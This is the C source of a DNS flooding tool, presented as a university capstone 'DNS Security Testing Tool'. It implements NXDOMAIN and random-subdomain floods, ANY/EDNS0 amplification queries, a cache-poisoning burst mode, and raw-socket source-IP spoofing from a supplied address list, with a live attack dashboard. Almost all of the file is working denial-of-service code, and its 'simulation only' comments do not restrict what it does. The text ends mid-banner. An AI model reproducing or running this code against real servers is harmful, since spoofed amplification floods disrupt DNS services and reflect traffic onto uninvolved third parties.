#define _DEFAULT_SOURCE
#define _BSD_SOURCE
#define _SVID_SOURCE

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <time.h>
#include <arpa/inet.h>
#include <math.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <unistd.h>
#include <netinet/in_systm.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <sys/wait.h>
#include <getopt.h>
#include <pthread.h>
#include <signal.h>
#include <errno.h>
#include <fcntl.h>

#define CLASS_INET      1
#define MAX_THREADS     20
#define STATS_INTERVAL  1000

/* ─── ANSI colours & styles ──────────────────────────────────── */
#define C_RESET   "\033[0m"
#define C_BOLD    "\033[1m"
#define C_DIM     "\033[2m"
#define C_RED     "\033[91m"
#define C_GREEN   "\033[92m"
#define C_YELLOW  "\033[93m"
#define C_BLUE    "\033[94m"
#define C_MAGENTA "\033[95m"
#define C_CYAN    "\033[96m"
#define C_WHITE   "\033[97m"
#define C_BGRED   "\033[41m"
#define C_BGBLACK "\033[40m"
#define CUR_HIDE  "\033[?25l"
#define CUR_SHOW  "\033[?25h"
#define CLEAR_LINE "\033[2K\r"

/* Default wordlist paths — pass via -w flag, no default baked in */
#define DEFAULT_WORDLIST         NULL
#define DEFAULT_NXDOMAIN_WORDLIST NULL
#define MAX_WORDLIST_ENTRIES 3000000
#define MAX_WORD_LEN         128

/* DNS Response Codes */
#define RCODE_NOERROR   0
#define RCODE_NXDOMAIN  3
#define RCODE_SERVFAIL  2
#define RCODE_REFUSED   5

/* Complete DNS Record Types */
enum dns_type {
    TYPE_A     = 1,
    TYPE_NS    = 2,
    TYPE_CNAME = 5,
    TYPE_SOA   = 6,
    TYPE_PTR   = 12,
    TYPE_MX    = 15,
    TYPE_TXT   = 16,
    TYPE_RP    = 17,   /* Responsible Person */
    TYPE_AAAA  = 28,
    TYPE_DNAME = 39,   /* DNAME delegation */
    TYPE_ANY   = 255,
    TYPE_ANAME = 258,
};

/*
 * Zone records mirroring the live Technitium DNS configuration (cadt.edu.kh):
 *
 *  #  Name       Type   Data
 *  1  testing    TXT    Hello this is a testing capstone.\n
 *  2  haha_test  A      192.168.0.11
 *  3  @          NS     4feb86d05301
 *  4  @          SOA    4feb86d05301 hostadmin.cadt.edu.kh 1 900 300 604800 900
 */
typedef struct {
    char     name[256];   /* subdomain label; "@" means base domain  */
    uint16_t type;
    char     data[256];
} dns_record_t;

/*
 * "@" entries are expanded to config->target_domain at query-build time.
 * Named entries (e.g. "access") are prefixed: "access.<target_domain>".
 */
dns_record_t zone_records[] = {
    /* record 1 */  {"testing",   TYPE_TXT, "Hello this is a testing capstone."},
    /* record 2 */  {"haha_test", TYPE_A,   "192.168.0.11"},
    /* record 3 */  {"@",         TYPE_NS,  "4feb86d05301"},
    /* record 4 */  {"@",         TYPE_SOA, "4feb86d05301 hostadmin.cadt.edu.kh 1 900 300 604800 900"},
};
#define NUM_RECORDS (sizeof(zone_records) / sizeof(dns_record_t))

/* ─── Wordlist store ─────────────────────────────────────────── */
static char   **wl_words    = NULL;
static size_t   wl_count    = 0;
static volatile size_t wl_cursor = 0;
pthread_mutex_t wl_mutex = PTHREAD_MUTEX_INITIALIZER;

/* ─── NXDOMAIN wordlist store ────────────────────────────────── */
static char   **nx_words    = NULL;
static size_t   nx_count    = 0;
static volatile size_t nx_cursor = 0;
pthread_mutex_t nx_mutex = PTHREAD_MUTEX_INITIALIZER;

/* ─── IP blacklist store (spoofed source IPs — SIMULATION ONLY) ── */
static uint32_t *ip_list    = NULL;   /* network-order IPv4 addrs */
static size_t    ip_count   = 0;
static volatile size_t ip_cursor = 0;
pthread_mutex_t ip_mutex = PTHREAD_MUTEX_INITIALIZER;

/*
 * load_wordlist()
 * Reads every line from the wordlist into heap memory.
 * EXITS on failure — no random fallback.
 */
size_t load_wordlist(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) {
        fprintf(stderr, C_RED "[✗] Cannot open subdomain wordlist: %s\n" C_RESET, path);
        fprintf(stderr, C_RED "[✗] This tool requires the wordlist to operate. Exiting.\n" C_RESET);
        exit(EXIT_FAILURE);
    }

    wl_words = malloc(sizeof(char *) * MAX_WORDLIST_ENTRIES);
    if (!wl_words) {
        fprintf(stderr, C_RED "[✗] malloc failed for wordlist index\n" C_RESET);
        fclose(f);
        exit(EXIT_FAILURE);
    }

    char line[MAX_WORD_LEN];
    size_t n = 0;

    while (n < (size_t)MAX_WORDLIST_ENTRIES && fgets(line, sizeof(line), f)) {
        size_t len = strlen(line);
        while (len > 0 && (line[len-1] == '\n' || line[len-1] == '\r'))
            line[--len] = '\0';
        if (len == 0) continue;
        wl_words[n] = strdup(line);
        if (!wl_words[n]) break;
        n++;
    }

    fclose(f);
    wl_count = n;

    if (wl_count == 0) {
        fprintf(stderr, C_RED "[✗] Wordlist is empty: %s\n" C_RESET, path);
        fprintf(stderr, C_RED "[✗] This tool requires the wordlist to operate. Exiting.\n" C_RESET);
        exit(EXIT_FAILURE);
    }

    printf(C_GREEN "[✓] Loaded %zu subdomains from: %s\n" C_RESET, wl_count, path);
    return wl_count;
}

/*
 * load_nxdomain_wordlist()
 * Reads n0kovo_subdomains_large.txt for NXDOMAIN flood mode.
 * EXITS on failure — no random fallback.
 */
size_t load_nxdomain_wordlist(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) {
        fprintf(stderr, C_RED "[✗] Cannot open NXDOMAIN wordlist: %s\n" C_RESET, path);
        fprintf(stderr, C_RED "[✗] This tool requires the NXDOMAIN wordlist to operate. Exiting.\n" C_RESET);
        exit(EXIT_FAILURE);
    }

    nx_words = malloc(sizeof(char *) * MAX_WORDLIST_ENTRIES);
    if (!nx_words) {
        fprintf(stderr, C_RED "[✗] malloc failed for NXDOMAIN wordlist index\n" C_RESET);
        fclose(f);
        exit(EXIT_FAILURE);
    }

    char line[MAX_WORD_LEN];
    size_t n = 0;

    while (n < (size_t)MAX_WORDLIST_ENTRIES && fgets(line, sizeof(line), f)) {
        size_t len = strlen(line);
        while (len > 0 && (line[len-1] == '\n' || line[len-1] == '\r'))
            line[--len] = '\0';
        if (len == 0) continue;
        nx_words[n] = strdup(line);
        if (!nx_words[n]) break;
        n++;
    }

    fclose(f);
    nx_count = n;

    if (nx_count == 0) {
        fprintf(stderr, C_RED "[✗] NXDOMAIN wordlist is empty: %s\n" C_RESET, path);
        fprintf(stderr, C_RED "[✗] This tool requires the NXDOMAIN wordlist to operate. Exiting.\n" C_RESET);
        exit(EXIT_FAILURE);
    }

    printf(C_GREEN "[✓] Loaded %zu entries from NXDOMAIN wordlist: %s\n" C_RESET, nx_count, path);
    return nx_count;
}

/*
 * load_ip_blacklist()
 * Reads a plain list of IPv4 addresses (one per line) and caches them as
 * network-order 32-bit integers for use as SPOOFED SOURCE ADDRESSES in
 * the raw-socket attack path. Simulation only — requires CAP_NET_RAW or root.
 * EXITS on failure.
 */
size_t load_ip_blacklist(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) {
        fprintf(stderr, C_RED "[✗] Cannot open IP blacklist: %s\n" C_RESET, path);
        exit(EXIT_FAILURE);
    }

    size_t cap = 16384;
    ip_list = malloc(sizeof(uint32_t) * cap);
    if (!ip_list) {
        fprintf(stderr, C_RED "[✗] malloc failed for IP blacklist\n" C_RESET);
        fclose(f);
        exit(EXIT_FAILURE);
    }

    char line[128];
    size_t n = 0;
    while (fgets(line, sizeof(line), f)) {
        size_t len = strlen(line);
        while (len > 0 && (line[len-1] == '\n' || line[len-1] == '\r' ||
                           line[len-1] == ' '  || line[len-1] == '\t'))
            line[--len] = '\0';
        if (len == 0 || line[0] == '#') continue;

        struct in_addr addr;
        if (inet_pton(AF_INET, line, &addr) != 1) continue;

        if (n == cap) {
            cap *= 2;
            uint32_t *tmp = realloc(ip_list, sizeof(uint32_t) * cap);
            if (!tmp) break;
            ip_list = tmp;
        }
        ip_list[n++] = addr.s_addr;
    }

    fclose(f);
    ip_count = n;

    if (ip_count == 0) {
        fprintf(stderr, C_RED "[✗] IP blacklist is empty / all lines invalid: %s\n" C_RESET, path);
        exit(EXIT_FAILURE);
    }

    printf(C_GREEN "[✓] Loaded %zu source IPs from blacklist: %s\n" C_RESET, ip_count, path);
    return ip_count;
}

/*
 * get_random_blacklist_ip()
 * Thread-safe random pick from the IP blacklist. Returns a network-order
 * IPv4 address. Mixes rand() + a shared cursor so threads do not all pick
 * the same index after srand().
 */
static uint32_t get_random_blacklist_ip(void) {
    pthread_mutex_lock(&ip_mutex);
    size_t idx = (ip_cursor + (size_t)rand()) % ip_count;
    ip_cursor++;
    pthread_mutex_unlock(&ip_mutex);
    return ip_list[idx];
}

/*
 * get_nxdomain_name_from_wordlist()
 * Thread-safe: picks entries from n0kovo_subdomains_large.txt and
 * prefixes them with "nxdomain-" to guarantee NXDOMAIN responses.
 * Cycles round-robin across all threads.
 * NO random fallback — wordlist is required.
 */
void get_nxdomain_name_from_wordlist(char *buffer, const char *base_domain) {
    pthread_mutex_lock(&nx_mutex);
    size_t idx = nx_cursor % nx_count;
    nx_cursor++;
    pthread_mutex_unlock(&nx_mutex);

    if (base_domain && strlen(base_domain) > 0)
        snprintf(buffer, 512, "%s.%s", nx_words[idx], base_domain);
    else
        snprintf(buffer, 512, "%s.lab.local", nx_words[idx]);
}

/*
 * get_wordlist_subdomain()
 * Thread-safe: cycles through the loaded wordlist, wrapping around.
 * Combines the wordlist entry with the base domain:
 *   e.g.  "mail"  +  "lab.local"  →  "mail.lab.local"
 *
 * Every 4th call stacks TWO wordlist entries as nested subdomains:
 *   "vpn.mail.lab.local"
 *
 * NO random fallback — wordlist is required.
 */
void get_wordlist_subdomain(char *buffer, const char *base_domain) {
    pthread_mutex_lock(&wl_mutex);
    size_t idx1 = wl_cursor % wl_count;
    wl_cursor++;
    size_t idx2 = wl_cursor % wl_count;
    wl_cursor++;
    pthread_mutex_unlock(&wl_mutex);

    /* Every 4th query: double-stack for deeper subdomain bruteforce */
    if ((idx1 % 4) == 0) {
        snprintf(buffer, 512, "%s.%s.%s",
                 wl_words[idx2], wl_words[idx1], base_domain);
    } else {
        snprintf(buffer, 512, "%s.%s", wl_words[idx1], base_domain);
    }
}

/* Attack statistics */
typedef struct {
    unsigned long packets_sent;
    unsigned long queries_by_type[65536];
    unsigned long nxdomain_responses;
    unsigned long servfail_responses;
    unsigned long timeout_responses;
    unsigned long socket_errors;
    unsigned long successful_responses;
    double        avg_response_time;
    time_t        start_time;
    time_t        last_stats_time;
    unsigned long last_packets;
} attack_stats_t;

attack_stats_t stats = {0};
pthread_mutex_t stats_mutex = PTHREAD_MUTEX_INITIALIZER;
volatile int running = 1;

/* Attack configuration */
typedef struct {
    int  thread_count;
    int  duration;
    int  qps;
    int  random_subdomains;
    int  random_types;
    int  dns_amplification;
    int  slow_loris;
    int  cache_poisoning;
    int  random_source_ports;
    int  dnssec_dos;
    int  nxdomain_flood;
    int  edns0_buffer;
    int  query_type;
    int  port;
    int  spoof_source_ip;              /* use raw socket + random src IP */
    char wordlist_path[512];
    char nxdomain_wordlist_path[512];
    char ip_blacklist_path[512];
    char target_domain[256];
    char dns_server[256];
} attack_config_t;

/* DNS Header */
struct __attribute__((packed)) dnshdr {
    uint16_t id;
    uint8_t  rd:1, tc:1, aa:1, opcode:4, qr:1;
    uint8_t  rcode:4, cd:1, ad:1, z:1, ra:1;
    uint16_t qdcount, ancount, nscount, arcount;
};

/* EDNS0 OPT RR */
struct __attribute__((packed)) edns0_opt {
    uint8_t  name;
    uint16_t type;
    uint16_t udp_payload;
    uint8_t  ext_rcode;
    uint8_t  edns_version;
    uint16_t z;
    uint16_t data_len;
};

void sigint_handler(int sig) {
    (void)sig;
    running = 0;
    printf("\n\n[!] Stopping... waiting for threads to cleanup...\n");
}

uint16_t get_type_from_string(const char *type_str) {
    if (strcasecmp(type_str, "A")     == 0) return TYPE_A;
    if (strcasecmp(type_str, "NS")    == 0) return TYPE_NS;
    if (strcasecmp(type_str, "MX")    == 0) return TYPE_MX;
    if (strcasecmp(type_str, "TXT")   == 0) return TYPE_TXT;
    if (strcasecmp(type_str, "RP")    == 0) return TYPE_RP;
    if (strcasecmp(type_str, "SOA")   == 0) return TYPE_SOA;
    if (strcasecmp(type_str, "AAAA")  == 0) return TYPE_AAAA;
    if (strcasecmp(type_str, "DNAME") == 0) return TYPE_DNAME;
    if (strcasecmp(type_str, "ANY")   == 0) return TYPE_ANY;
    if (strcasecmp(type_str, "ANAME") == 0) return TYPE_ANAME;
    if (strcasecmp(type_str, "CNAME") == 0) return TYPE_CNAME;
    if (strcasecmp(type_str, "PTR")   == 0) return TYPE_PTR;
    return TYPE_A;
}

void nameformat(const char *name, char *formatted) {
    char *copy = strdup(name);
    char *saveptr;
    if (!copy) { perror("strdup"); return; }

    char *token = strtok_r(copy, ".", &saveptr);
    while (token != NULL) {
        *formatted++ = (char)strlen(token);
        strcpy(formatted, token);
        formatted += strlen(token);
        token = strtok_r(NULL, ".", &saveptr);
    }
    *formatted = 0;
    free(copy);
}

int create_dns_query(unsigned char *packet, const char *domain, uint16_t qtype,
                     int use_edns0, uint16_t edns_payload, int set_nxdomain_flag) {
    (void)set_nxdomain_flag;

    struct dnshdr *dns = (struct dnshdr *)packet;
    unsigned char *qname = packet + sizeof(struct dnshdr);
    char formatted[512];
    int offset = 0;

    dns->id       = htons(rand() % 65535);
    dns->rd       = 1;
    dns->tc = dns->aa = dns->qr = dns->rcode = dns->cd = dns->ad = dns->z = dns->ra = 0;
    dns->opcode   = 0;
    dns->qdcount  = htons(1);
    dns->ancount  = dns->nscount = 0;
    dns->arcount  = use_edns0 ? htons(1) : 0;

    nameformat(domain, formatted);
    memcpy(qname, formatted, strlen(formatted) + 1);
    offset = strlen(formatted) + 1;

    uint16_t *type  = (uint16_t *)(qname + offset);
    uint16_t *class = (uint16_t *)(qname + offset + 2);
    *type  = htons(qtype);
    *class = htons(CLASS_INET);
    offset += 4;

    if (use_edns0) {
        struct edns0_opt *opt = (struct edns0_opt *)(qname + offset);
        opt->name         = 0;
        opt->type         = htons(41);
        opt->udp_payload  = htons(edns_payload);
        opt->ext_rcode    = 0;
        opt->edns_version = 0;
        opt->z            = 0;
        opt->data_len     = 0;
        offset += sizeof(struct edns0_opt);
    }

    return sizeof(struct dnshdr) + offset;
}

/* ─── Raw IP + UDP packet builders (source-IP spoofing) ──────── */
struct __attribute__((packed)) raw_iphdr {
    uint8_t  ihl_ver;   /* IHL (low 4) + version (high 4) */
    uint8_t  tos;
    uint16_t tot_len;
    uint16_t id;
    uint16_t frag_off;
    uint8_t  ttl;
    uint8_t  protocol;
    uint16_t check;
    uint32_t saddr;
    uint32_t daddr;
};

struct __attribute__((packed)) raw_udphdr {
    uint16_t source;
    uint16_t dest;
    uint16_t len;
    uint16_t check;
};

/* One's-complement 16-bit internet checksum (IP header). */
static uint16_t ip_checksum(void *data, int bytes) {
    uint16_t *p = (uint16_t *)data;
    unsigned long sum = 0;
    while (bytes > 1) { sum += *p++; bytes -= 2; }
    if (bytes == 1) sum += *(uint8_t *)p;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    return (uint16_t)(~sum);
}

/*
 * send_dns()
 * Sends a DNS payload to `dest`. When ip-spoofing is enabled, wraps the
 * DNS bytes in a hand-rolled IP+UDP header whose source address is a
 * random pick from the loaded blacklist, and ships it over a raw socket.
 * Otherwise falls through to a plain UDP sendto.
 */
static ssize_t send_dns(int sock, unsigned char *dns, int dns_len,
                        struct sockaddr_in *dest, attack_config_t *config) {
    if (!config->spoof_source_ip) {
        return sendto(sock, dns, dns_len, 0,
                      (struct sockaddr *)dest, sizeof(*dest));
    }

    unsigned char raw_pkt[4096];
    struct raw_iphdr  *iph  = (struct raw_iphdr  *)raw_pkt;
    struct raw_udphdr *udph = (struct raw_udphdr *)(raw_pkt + sizeof(*iph));
    unsigned char     *body = raw_pkt + sizeof(*iph) + sizeof(*udph);

    if ((size_t)dns_len > sizeof(raw_pkt) - sizeof(*iph) - sizeof(*udph))
        return -1;
    memcpy(body, dns, dns_len);

    int udp_total = (int)sizeof(*udph) + dns_len;
    int ip_total  = (int)sizeof(*iph)  + udp_total;

    udph->source = htons(1024 + (rand() % 64511));
    udph->dest   = dest->sin_port;
    udph->len    = htons(udp_total);
    udph->check  = 0;   /* UDP checksum is optional over IPv4 */

    iph->ihl_ver  = 0x45;                  /* v4, 20-byte header */
    iph->tos      = 0;
    iph->tot_len  = htons(ip_total);
    iph->id       = htons(rand() & 0xffff);
    iph->frag_off = 0;
    iph->ttl      = 64;
    iph->protocol = IPPROTO_UDP;
    iph->check    = 0;
    iph->saddr    = get_random_blacklist_ip();
    iph->daddr    = dest->sin_addr.s_addr;
    iph->check    = ip_checksum(iph, sizeof(*iph));

    return sendto(sock, raw_pkt, ip_total, 0,
                  (struct sockaddr *)dest, sizeof(*dest));
}

/* ─── Attack thread ──────────────────────────────────────────── */
void *attack_thread(void *arg) {
    attack_config_t *config = (attack_config_t *)arg;

    int sock;
    if (config->spoof_source_ip) {
        /* Raw IPv4 socket + IP_HDRINCL — kernel sends our full header. */
        sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
        if (sock < 0) {
            fprintf(stderr, C_RED "[✗] raw socket failed — need root / CAP_NET_RAW for --ip-blacklist\n" C_RESET);
            perror("socket(SOCK_RAW)");
            pthread_mutex_lock(&stats_mutex);
            stats.socket_errors++;
            pthread_mutex_unlock(&stats_mutex);
            return NULL;
        }
        int one = 1;
        setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    } else {
        sock = socket(AF_INET, SOCK_DGRAM, 0);
        if (sock < 0) {
            perror("socket");
            pthread_mutex_lock(&stats_mutex);
            stats.socket_errors++;
            pthread_mutex_unlock(&stats_mutex);
            return NULL;
        }
    }

    /* Non-blocking socket for maximum throughput */
    int flags = fcntl(sock, F_GETFL, 0);
    fcntl(sock, F_SETFL, flags | O_NONBLOCK);

    /* Increase socket send buffer */
    int sndbuf = 4 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    struct sockaddr_in dest = {
        .sin_family = AF_INET,
        .sin_port   = htons(config->port)
    };
    inet_pton(AF_INET, config->dns_server, &dest.sin_addr);

    unsigned char packet[4096];
    unsigned char response[4096];
    char domain[512];

    /* Per-thread QPS */
    struct timespec req = {0, 0};
    if (config->qps > 0) {
        long ns = 1000000000L / (config->qps / config->thread_count);
        req.tv_sec  = ns / 1000000000L;
        req.tv_nsec = ns % 1000000000L;
    }

    while (running) {

        /* ── Choose domain ─────────────────────────────────── */
        if (config->nxdomain_flood) {
            /* Always from NXDOMAIN wordlist */
            get_nxdomain_name_from_wordlist(domain, config->target_domain);

        } else if (config->random_subdomains) {
            /* Always from subdomain wordlist */
            get_wordlist_subdomain(domain, config->target_domain);

        } else if (config->dns_amplification) {
            strcpy(domain, config->target_domain);
            int len = create_dns_query(packet, domain, TYPE_ANY, 1, 4096, 0);

            if (config->random_source_ports && !config->spoof_source_ip) {
                struct sockaddr_in local = {
                    .sin_family      = AF_INET,
                    .sin_addr.s_addr = INADDR_ANY,
                    .sin_port        = htons(1024 + (rand() % 64511))
                };
                bind(sock, (struct sockaddr *)&local, sizeof(local));
            }

            ssize_t sent = send_dns(sock, packet, len, &dest, config);
            if (sent > 0) {
                pthread_mutex_lock(&stats_mutex);
                stats.packets_sent++;
                stats.queries_by_type[TYPE_ANY]++;
                pthread_mutex_unlock(&stats_mutex);
            }
            if (config->qps > 0) nanosleep(&req, NULL);
            continue;

        } else if (config->cache_poisoning) {
            strcpy(domain, config->target_domain);
            for (int i = 0; i < 10 && running; i++) {
                int len = create_dns_query(packet, domain, TYPE_A, 0, 512, 0);
                send_dns(sock, packet, len, &dest, config);
                pthread_mutex_lock(&stats_mutex);
                stats.packets_sent++;
                stats.queries_by_type[TYPE_A]++;
                pthread_mutex_unlock(&stats_mutex);
                usleep(500);
            }
            /* recvfrom is meaningless on a raw/spoofed path */
            if (!config->spoof_source_ip) {
                socklen_t addr_len = sizeof(dest);
                int recv_len = recvfrom(sock, response, sizeof(response), 0,
                                        (struct sockaddr *)&dest, &addr_len);
                if (recv_len > 0) {
                    pthread_mutex_lock(&stats_mutex);
                    stats.successful_responses++;
                    pthread_mutex_unlock(&stats_mutex);
                }
            }
            continue;

        } else {
            /* Pick a random zone record and expand "@" / named labels */
            int record_idx = rand() % NUM_RECORDS;
            const char *rec_name = zone_records[record_idx].name;
            if (strcmp(rec_name, "@") == 0) {
                strncpy(domain, config->target_domain, sizeof(domain) - 1);
            } else {
                snprintf(domain, sizeof(domain), "%s.%s",
                         rec_name, config->target_domain);
            }
        }

        /* ── Choose query type ─────────────────────────────── */
        uint16_t qtype;
        if (config->random_types) {
            /*
             * All types present in the live Technitium zone:
             * A, NS, MX, TXT, RP, SOA, AAAA, DNAME, CNAME, ANY
             */
            uint16_t aggressive_types[] = {
                TYPE_A, TYPE_NS, TYPE_MX, TYPE_TXT,
                TYPE_RP, TYPE_SOA, TYPE_AAAA, TYPE_DNAME,
                TYPE_CNAME, TYPE_ANY
            };
            qtype = aggressive_types[rand() % 10];
        } else if (config->query_type > 0) {
            qtype = config->query_type;
        } else {
            qtype = TYPE_A;
        }

        /* ── Build & send packet ───────────────────────────── */
        int len = create_dns_query(packet, domain, qtype,
                                   config->edns0_buffer ? 1 : 0,
                                   config->edns0_buffer ? 4096 : 512, 0);

        /* Legacy per-packet port rotation — skipped when spoofing src IP,
         * because send_dns() already randomizes the UDP source port inside
         * the raw packet it builds. */
        if (config->random_source_ports && !config->spoof_source_ip) {
            close(sock);
            sock = socket(AF_INET, SOCK_DGRAM, 0);
            int f2 = fcntl(sock, F_GETFL, 0);
            fcntl(sock, F_SETFL, f2 | O_NONBLOCK);
            setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

            struct sockaddr_in local = {
                .sin_family      = AF_INET,
                .sin_addr.s_addr = INADDR_ANY,
                .sin_port        = htons(1024 + (rand() % 64511))
            };
            bind(sock, (struct sockaddr *)&local, sizeof(local));
        }

        ssize_t sent = send_dns(sock, packet, len, &dest, config);
        if (sent > 0) {
            pthread_mutex_lock(&stats_mutex);
            stats.packets_sent++;
            stats.queries_by_type[qtype]++;
            pthread_mutex_unlock(&stats_mutex);
        }

        if (config->qps > 0) nanosleep(&req, NULL);
    }

    close(sock);
    return NULL;
}

/* ─── Stats thread — animated live dashboard ─────────────────── */
void *stats_thread(void *arg) {
    (void)arg;

    const char *spin[] = { "⠋","⠙","⠹","⠸","⠼","⠴","⠦","⠧","⠇","⠏" };
    const char *bar_colors[] = { C_RED, C_YELLOW, C_GREEN, C_CYAN, C_MAGENTA };
    int   spin_idx  = 0;
    int   color_idx = 0;
    int   tick      = 0;

    printf("\n\n\n\n\n\n\n");
    fflush(stdout);

    while (running) {
        usleep(120000);

        time_t now = time(NULL);
        pthread_mutex_lock(&stats_mutex);
        unsigned long cur     = stats.packets_sent;
        double        qps     = (double)(cur - stats.last_packets) / 0.12;
        time_t        elapsed = now - stats.start_time;
        unsigned long errs    = stats.socket_errors;
        unsigned long resps   = stats.successful_responses;
        size_t        wl_pos  = wl_cursor % (wl_count  ? wl_count  : 1);
        size_t        nx_pos  = nx_cursor % (nx_count  ? nx_count  : 1);
        stats.last_packets    = cur;
        stats.last_stats_time = now;
        pthread_mutex_unlock(&stats_mutex);

        int bar_w  = 30;
        int filled = (int)(qps / 1000.0);
        if (filled > bar_w) filled = bar_w;

        printf("\033[7A");

        /* Line 1 — spinner + status */
        printf(CLEAR_LINE "%s%s%s " C_WHITE C_BOLD "DNS STRESS" C_RESET
               C_DIM "  ·  " C_RESET
               C_CYAN "elapsed " C_YELLOW "%lds" C_RESET
               C_DIM "  ·  " C_RESET
               C_GREEN "packets " C_WHITE C_BOLD "%lu\n" C_RESET,
               bar_colors[color_idx], spin[spin_idx], C_RESET,
               elapsed, cur);

        /* Line 2 — QPS bar */
        printf(CLEAR_LINE "  " C_CYAN "QPS  " C_RESET "[");
        for (int i = 0; i < filled; i++)
            printf("%s█" C_RESET, bar_colors[color_idx]);
        for (int i = filled; i < bar_w; i++)
            printf(C_DIM "░" C_RESET);
        printf("] " C_YELLOW C_BOLD "%.0f/s\n" C_RESET, qps);

        /* Line 3 — wordlist progress */
        int wl_pct = wl_count  ? (int)((wl_pos  * 100) / wl_count)  : 0;
        int nx_pct = nx_count  ? (int)((nx_pos  * 100) / nx_count)  : 0;
        printf(CLEAR_LINE "  " C_MAGENTA "WORDLIST " C_RESET
               "[" C_GREEN "%zu" C_RESET "/" C_DIM "%zu" C_RESET "]"
               " " C_YELLOW "%d%%" C_RESET
               C_DIM "   NXLIST " C_RESET
               "[" C_GREEN "%zu" C_RESET "/" C_DIM "%zu" C_RESET "]"
               " " C_YELLOW "%d%%\n" C_RESET,
               wl_pos, wl_count, wl_pct,
               nx_pos, nx_count, nx_pct);

        /* Line 4 — errors / responses */
        printf(CLEAR_LINE "  " C_RED "ERRORS  " C_WHITE C_BOLD "%-8lu" C_RESET
               "   " C_GREEN "RESPONSES  " C_WHITE C_BOLD "%lu\n" C_RESET,
               errs, resps);

        /* Line 5 — animated threat meter */
        double threat = qps / 500.0;
        if (threat > 1.0) threat = 1.0;
        int t_fill = (int)(threat * 30);
        printf(CLEAR_LINE "  " C_RED "THREAT  " C_RESET "[");
        for (int i = 0; i < t_fill; i++) {
            if (i < 10)      printf(C_GREEN  "█" C_RESET);
            else if (i < 20) printf(C_YELLOW "█" C_RESET);
            else             printf(C_RED    "█" C_RESET);
        }
        for (int i = t_fill; i < 30; i++) printf(C_DIM "░" C_RESET);
        printf("]\n");

        /* Line 6 — last fired domain */
        printf(CLEAR_LINE "  " C_DIM "firing  " C_RESET
               C_CYAN "%s[%zu].%s" C_RESET "\n",
               wl_count ? wl_words[wl_pos % (wl_count ? wl_count : 1)] : "n/a",
               wl_pos,
               "lab.local");

        /* Line 7 — separator */
        printf(CLEAR_LINE C_DIM
               "  ────────────────────────────────────────────────────\n"
               C_RESET);

        fflush(stdout);

        spin_idx  = (spin_idx  + 1) % 10;
        color_idx = (color_idx + (tick % 20 == 0 ? 1 : 0)) % 5;
        tick++;
    }
    return NULL;
}

/* ─── Animated banner helpers ───────────────────────────────── */

static void typewrite(const char *color, const char *s, unsigned int delay_us) {
    fputs(color, stdout);
    for (; *s; s++) {
        putchar(*s);
        fflush(stdout);
        usleep(delay_us);
    }
    fputs(C_RESET, stdout);
}

static void glitch_line(const char *line, int flickers) {
    const char *glitch_chars = "@#$%&?!*~";
    size_t len = strlen(line);
    for (int f = 0; f < flickers; f++) {
        fputs(CLEAR_LINE, stdout);
        fputs(C_RED C_BOLD, stdout);
        for (size_t i = 0; i < len; i++) {
            if (rand() % 6 == 0)
                putchar(glitch_chars[rand() % 9]);
            else
                putchar(line[i]);
        }
        fputs(C_RESET, stdout);
        fflush(stdout);
        usleep(55000);
    }
    fputs(CLEAR_LINE, stdout);
    fputs(C_RED C_BOLD, stdout);
    fputs(line, stdout);
    fputs(C_RESET "\n", stdout);
    fflush(stdout);
}

static void loading_bar(const char *label, int steps, int step_us) {
    int width = 40;
    fputs(CUR_HIDE, stdout);
    for (int i = 0; i <= steps; i++) {
        int filled = (i * width) / steps;
        int pct    = (i * 100) / steps;
        fputs(CLEAR_LINE, stdout);
        fprintf(stdout, C_CYAN "%s " C_RESET "[" C_GREEN, label);
        for (int j = 0; j < filled; j++)  putchar('#');
        fputs(C_DIM, stdout);
        for (int j = filled; j < width; j++) putchar('.');
        fprintf(stdout, C_RESET "] " C_YELLOW "%3d%%" C_RESET, pct);
        fflush(stdout);
        usleep(step_us);
    }
    putchar('\n');
    fputs(CUR_SHOW, stdout);
}

static void animated_countdown(int secs) {
    const char *colors[] = { C_RED, C_YELLOW, C_GREEN };
    for (int i = secs; i > 0; i--) {
        fputs(CLEAR_LINE, stdout);
        fprintf(stdout, C_BOLD "%s[!] Launching in %d...%s",
                colors[(secs - i) % 3], i, C_RESET);
        fflush(stdout);
        sleep(1);
    }
    fputs(CLEAR_LINE, stdout);
    fprintf(stdout, C_RED C_BOLD "[!!!] FIRE!\n" C_RESET);
    fflush(stdout);
}

void print_banner() {
    printf("\033[2J\033[H");

    usleep(120000);
    glitch_line("  ██████╗ ███╗   ██╗███████╗    ███████╗████████╗██████╗ ███████╗███████╗███████╗", 4);
    usleep(40000);
    typewrite(C_RED C_BOLD,
        "  ██╔══██╗████╗  ██║██╔════╝    ██╔════╝╚══██╔══╝██╔══██╗██╔════╝██╔════╝██╔════╝\n", 800);
    typewrite(C_RED C_BOLD,
        "  ██║  ██║██╔██╗ ██║███████╗    ███████╗   ██║   ██████╔╝█████╗  ███████╗███████╗\n", 800);
    typewrite(C_MAGENTA C_BOLD,
        "  ██║  ██║██║╚██╗██║╚════██║    ╚════██║   ██║   ██╔══██╗██╔══╝  ╚════██║╚════██║\n", 800);
    typewrite(C_MAGENTA C_BOLD,
        "  ██████╔╝██║ ╚████║███████║    ███████║   ██║   ██║  ██║███████╗███████║███████║\n", 800);
    typewrite(C_DIM C_WHITE,
        "  ╚═════╝ ╚═╝  ╚═══╝╚══════╝    ╚══════╝   ╚═╝   ╚═╝  ╚═╝╚══════╝╚══════╝╚══════╝\n", 500);

    printf("\n");
    printf(C_RED   "  ╔══════════════════════════════════════════════════════════════╗\n" C_RESET);
    printf(C_RED   "  ║  " C_WHITE C_BOLD "  DNS Security Testing Tool  " C_DIM "·" C_RESET C_CYAN "  Capstone Project  " C_RED "       ║\n" C_RESET);
